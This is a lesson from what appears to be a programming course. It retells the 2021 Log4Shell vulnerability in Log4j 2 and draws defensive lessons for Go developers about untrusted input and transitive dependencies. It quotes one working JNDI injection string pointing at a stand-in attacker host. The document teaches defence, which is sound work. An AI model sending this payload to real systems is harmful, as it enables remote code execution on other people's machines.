---
id: i27-log4shell
title: Log4Shell: when writing a log line ran the attacker's code
track: stories
kind: incident
year: 2021
company: Apache Log4j (most Java systems)
tags: security, logging, untrusted input, dependencies
builds: p02, p06
summary: A logging library interpreted special syntax inside the messages it logged, so logging a username could load and run code from an attacker's server.
---
# Log4Shell: when writing a log line ran the attacker's code

**December 9, 2021.** A vulnerability in Log4j 2, the most widely used Java logging library, became public. Within hours, attackers were scanning the internet. Security teams around the world spent the holidays finding every place Java ran in their companies. It was rated at the maximum severity.

## The setting

Log4j 2 supported **lookups**: special syntax like `${java:version}` or `${env:USER}` inside log messages would be replaced with values when the message was formatted. One lookup type was **JNDI**, a Java API for looking up resources by name, which could fetch objects from remote LDAP servers.

Crucially, lookups were evaluated not just in the logging **configuration** but in the **message being logged**, including data from users.

## What happened

An attacker sends a request where some logged field contains:

```
${jndi:ldap://attacker.example/a}
```

It could be a User-Agent header, a username, a chat message. The application logs it (`log.info("login failed for {}", username)`), as applications do. Log4j sees the lookup, contacts the attacker's LDAP server, and receives a reference to a Java class, which, under common configurations, it loads and runs. **Remote code execution from a log line.**

The flaw was reported privately to Apache by Chen Zhaojun of Alibaba Cloud's security team in late November 2021. Early public exploitation included typing the string into Minecraft chat. Fixes came in several releases over the following weeks, ending with message lookups removed entirely.

## The root cause

A library that **treated data as code**. A feature that seemed convenient (dynamic substitution in log messages) applied to untrusted input, buried in a dependency so common that many teams didn't know they used it (it was often a transitive dependency).

## The lesson for you

- **Data must stay data.** This is the same class of bug as SQL injection (your Module 3 lesson on parameterised queries) and prompt injection ([i35](i35-chevy-chatbot-injection.md)): an interpreter applied to untrusted input.
- In Go, `slog` doesn't interpret message content. But `fmt.Sprintf(userInput)` as a format string, `template.HTML(userInput)`, or building SQL with `+` are the same mistake.
- **Know your transitive dependencies.** `go mod graph` and `govulncheck` answer "do we use this?" in seconds.
- **Log untrusted input as structured fields** (`slog.String("username", u)`), never by building the message string from it.

## Ask yourself

1. Where in your services do you interpret strings that came from users? (Templates, SQL, regex, Lua script names, file paths.)
2. In P06, merchants give you URLs. Which "interpreters" touch them? (DNS, the HTTP client's redirect logic.)
3. How quickly could you list every service in your company that depends on a given library?

*Sources: Apache Log4j security advisories for CVE-2021-44228 and follow-ups (December 2021).*
